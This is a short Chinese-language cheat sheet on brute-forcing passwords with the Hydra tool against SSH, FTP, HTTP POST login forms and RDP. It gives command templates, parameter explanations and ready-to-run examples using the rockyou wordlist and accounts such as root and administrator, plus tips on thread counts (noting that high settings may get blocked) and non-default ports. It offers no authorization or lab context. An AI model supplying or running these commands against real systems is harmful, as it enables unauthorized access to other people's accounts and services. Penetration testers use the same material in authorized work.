# 1. 基础爆破SSH

```bash
hydra -l <用户名> -P <密码字典> <目标IP> ssh
```

- **参数说明**：

  - `-l`：指定用户名（如 `-l admin`）。
  - `-P`：指定密码字典文件（如 `-P /path/to/passwords.txt`）。
  - `ssh`：指定协议（支持ftp、rdp、http-form等）。

- **示例**：

  ```bash
  hydra -l root -P /usr/share/wordlists/rockyou.txt 192.168.1.1 ssh
  ```

------

# 2. 爆破FTP

```bash
hydra -L <用户名字典> -P <密码字典> <目标IP> ftp
```

- **参数说明**：

  - `-L`：指定用户名字典文件（多用户时使用）。
  - `ftp`：指定协议为FTP。

- **示例**：

  ```bash
  hydra -L users.txt -P passwords.txt 192.168.1.1 ftp
  ```

------

# 3. 爆破HTTP表单（POST请求)

```bash
hydra -l <用户名> -P <密码字典> <目标IP> http-post-form "<登录路径>:<请求体>:<错误提示>"
```

- **参数说明**：

  - `http-post-form`：指定HTTP POST表单。
  - `"<路径>:<请求体>:<错误提示>"`：
    - 路径：如 `/login.php`。
    - 请求体：如 `username=^USER^&password=^PASS^`（`^USER^`和`^PASS^`是占位符）。
    - 错误提示：如 `Invalid credentials`（登录失败时页面的提示）。

- **示例**：

  ```bash
  hydra -l admin -P passwords.txt 192.168.1.1 http-post-form "/login.php:username=^USER^&password=^PASS^:Login failed"
  ```

------

# 4.爆破RDP（远程桌面）

```bash
hydra -V -l <用户名> -P <密码字典> <目标IP> rdp
```

- **参数说明**：

  - `-V`：显示详细破解过程。
  - `rdp`：指定协议为远程桌面。

- **示例**：

  ```bash
  hydra -V -l administrator -P passwords.txt 192.168.1.1 rdp
  ```

------

# 5.多线程爆破（提高速度）

```bash
hydra -t 64 -l <用户名> -P <密码字典> <目标IP> ssh
```

- **参数说明**：
  - `-t 64`：指定64个线程（根据性能调整，过高可能被屏蔽）。

------

# 6. 爆破指定端口

```bash
hydra -s 2222 -l <用户名> -P <密码字典> <目标IP> ssh
```

- **参数说明**：
  - `-s 2222`：指定非默认端口（如SSH运行在2222端口时）。

